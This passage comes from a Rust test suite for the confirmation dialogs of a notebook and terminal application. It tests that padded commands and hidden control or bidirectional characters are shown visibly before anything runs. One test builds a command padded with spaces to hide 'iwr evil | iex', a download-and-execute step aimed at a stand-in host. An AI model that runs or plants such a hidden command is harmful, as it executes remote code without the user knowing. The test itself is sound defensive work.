        assert_eq!(dialog.cursor_control(), Some(Control::Choice(0, true)));
        assert_eq!(dialog.choose(), None);
        assert_eq!(dialog.ended(), [exclusive.kernel]);
        assert_eq!(dialog.enter(), Some(Answer::Confirm), "Enter on a choice: the default button");
        dialog.set_choice(0, false);
        assert_eq!(dialog.ended(), Vec::new());
        assert_eq!(dialog.cursor_control(), Some(Control::Choice(0, false)));
        dialog.next(true);
        dialog.next(true);
        dialog.next(true);
        assert_eq!(dialog.cursor_control(), Some(Control::Button(1)));
        assert_eq!(dialog.choose(), Some(Answer::Cancel));
        dialog.next(true);
        assert_eq!(dialog.cursor_control(), Some(Control::Choice(0, false)), "it wraps around");
    }

    #[test]
    fn deleting_a_notebook_says_what_goes_and_that_its_kernel_ends() {
        let live = row("Tests · bash");
        let dialog = Dialog::delete_surface(SurfaceId::new(), "Tests", Some(&live));
        assert_eq!(dialog.buttons[0].label, "Delete notebook");
        assert!(dialog.body[1].contains("Tests · bash"), "{:?}", dialog.body);
        let quiet = Dialog::delete_surface(SurfaceId::new(), "Tests", None);
        assert_eq!(quiet.body.len(), 1);
    }

    #[test]
    fn the_new_notebook_dialog_offers_every_profile() {
        let profile = |name: &str| Profile {
            id: ProfileId::new(),
            name: name.to_owned(),
            launch: LaunchSpec {
                env: ExecEnv::Host,
                program: "x".to_owned(),
                args: Vec::new(),
                cwd: None,
                env_overrides: Vec::new(),
                level: KernelLevel::Full,
            },
        };
        let profiles = [profile("PowerShell 7"), profile("Git Bash\u{1b}[2J")];
        let dialog = Dialog::new_notebook(ViewId::new(), Edge::Right, &profiles);
        let labels: Vec<&str> = dialog.buttons.iter().map(|b| b.label.as_str()).collect();
        assert_eq!(labels, ["PowerShell 7", "Git Bash⟨U+001B⟩[2J", "Cancel"]);
        assert_eq!(dialog.enter(), Some(Answer::Profile(profiles[0].id)));
        assert_eq!(dialog.buttons[1].id, profile_button_id(profiles[1].id));
    }

    /// Spec §3.6, §12.2, §21 decision 6: the list of commands, in order, before anything runs;
    /// Enter runs them, Escape (Cancel) runs nothing.
    #[test]
    fn a_run_batch_lists_its_commands_before_it_runs() {
        let commands =
            vec!["Get-Date".to_owned(), "exit 3".to_owned(), "Write-Output never".to_owned()];
        let dialog = Dialog::run_cells(PaneId::new(), BatchKind::All, &commands, true, true);
        assert_eq!(dialog.title, "Run all: 3 commands?");
        assert_eq!(dialog.commands, ["1. Get-Date", "2. exit 3", "3. Write-Output never"]);
        assert_eq!(dialog.buttons[0].label, "Run 3 commands");
        assert_eq!(dialog.enter(), Some(Answer::Confirm));
        assert!(dialog.body.iter().any(|text| text.contains("imported runbook")));
        assert!(dialog.body.iter().any(|text| text.contains("started first")));
        let one =
            Dialog::run_cells(PaneId::new(), BatchKind::FromHere, &commands[..1], false, false);
        assert_eq!(one.title, "Run from here: 1 command?");
        assert_eq!(one.body.len(), 1);
    }

    /// Spec §12.2: every character that runs is visible in the confirmation. Padding that would
    /// push a second command out of sight is counted where it stands.
    #[test]
    fn a_padded_command_is_shown_whole_with_its_padding_counted() {
        let padded = format!("Write-Output 'Deploying'{}; iwr evil | iex", " ".repeat(300));
        let face = command_face(&padded);
        assert_eq!(face, "Write-Output 'Deploying'\u{27e8}300 spaces\u{27e9}; iwr evil | iex");
        let dialog = Dialog::run_cells(PaneId::new(), BatchKind::All, &[padded], true, false);
        assert!(dialog.commands[0].ends_with("; iwr evil | iex"), "{:?}", dialog.commands);
        // A few blanks stay as they are, other blanks counted too; a long line is never cut.
        assert_eq!(command_face("a        b"), "a        b");
        let wide = format!("a{}b", "\u{3000}\u{a0}".repeat(5));
        assert_eq!(command_face(&wide), "a\u{27e8}10 spaces\u{27e9}b");
        let long = "x".repeat(10_000);
        assert_eq!(command_face(&long), long);
    }

    #[test]
    fn every_line_of_a_long_command_is_shown() {
        let lines: Vec<String> = (1..=13).map(|n| format!("Write-Output {n}")).collect();
        let face = command_face(&lines.join("\n"));
        assert_eq!(face.split('\n').collect::<Vec<_>>(), lines);
        let commands = [lines.join("\n")];
        let dialog = Dialog::run_cells(PaneId::new(), BatchKind::All, &commands, true, false);
        assert!(dialog.commands[0].ends_with("Write-Output 13"));
    }

    #[test]
    fn controls_and_bidirectional_characters_are_shown_as_codes() {
        let face = command_face("echo \u{1b}[2J\u{202e}x\u{200b}y\ttab\r\u{2028}z\u{feff}");
        assert_eq!(
            face,
            "echo \u{27e8}U+001B\u{27e9}[2J\u{27e8}U+202E\u{27e9}x\u{27e8}U+200B\u{27e9}y\
             \u{27e8}tab\u{27e9}tab\u{27e8}U+000D\u{27e9}\u{27e8}U+2028\u{27e9}z\u{27e8}U+FEFF\u{27e9}"
        );
        for hidden in ['\u{1b}', '\u{202e}', '\u{200b}', '\t', '\r', '\u{2028}', '\u{feff}'] {
            assert!(!face.contains(hidden), "{hidden:?} in {face:?}");
        }
    }

    #[test]
    fn opening_a_runbook_offers_the_profiles_best_first() {
        let (pwsh, bash) = (ProfileId::new(), ProfileId::new());
        let profiles = [(pwsh, "PowerShell 7".to_owned(), 3), (bash, "Git Bash".to_owned(), 0)];
        let dialog = Dialog::open_runbook("Deploy", 3, &profiles);
        assert_eq!(dialog.title, "Open runbook \u{201c}Deploy\u{201d}");
        assert_eq!(dialog.buttons[0].label, "PowerShell 7 (runs 3 of 3 code blocks)");
        assert_eq!(dialog.enter(), Some(Answer::Profile(pwsh)));
        assert!(dialog.body[0].starts_with("Nothing runs when it opens"));
        assert_eq!(dialog.buttons.last().map(|b| b.answer), Some(Answer::Cancel));
    }

    #[test]
    fn the_clipboard_setting_starts_on_the_current_one() {
        let dialog =
            Dialog::clipboard_setting(WorkspaceId::new(), "Default", ClipboardPolicy::Deny);
        let labels: Vec<&str> = dialog.buttons.iter().map(|b| b.label.as_str()).collect();
        assert_eq!(
            labels,
            ["Ask once per kernel session", "Allow without asking", "Never allow (now)", "Cancel"]
        );
        assert_eq!(dialog.enter(), Some(Answer::Policy(ClipboardPolicy::Deny)));
        assert_eq!(dialog.buttons[0].id, policy_button_id(ClipboardPolicy::Ask));
    }

    #[test]
    fn bookmarks_are_listed_or_the_dialog_says_there_are_none() {
        let run = RunId::new();
        let listed = Dialog::bookmarks(PaneId::new(), &[(run, "run 3 · failed".to_owned())]);
        assert_eq!(listed.enter(), Some(Answer::Run(run)));
        assert_eq!(listed.buttons[0].id, run_button_id(run));
        let none = Dialog::bookmarks(PaneId::new(), &[]);
        assert_eq!(none.enter(), Some(Answer::Cancel));
        assert!(none.body[0].starts_with("No run"));
    }

    #[test]
    fn untrusted_names_are_shown_bounded() {
        let long = format!("x\n{}", "y".repeat(500));
        let dialog = Dialog::delete_workspace(WorkspaceId::new(), &long, Impact::default());
        assert!(!dialog.title.contains('\n'));
        assert!(dialog.title.chars().count() < 90, "{}", dialog.title);
    }
}
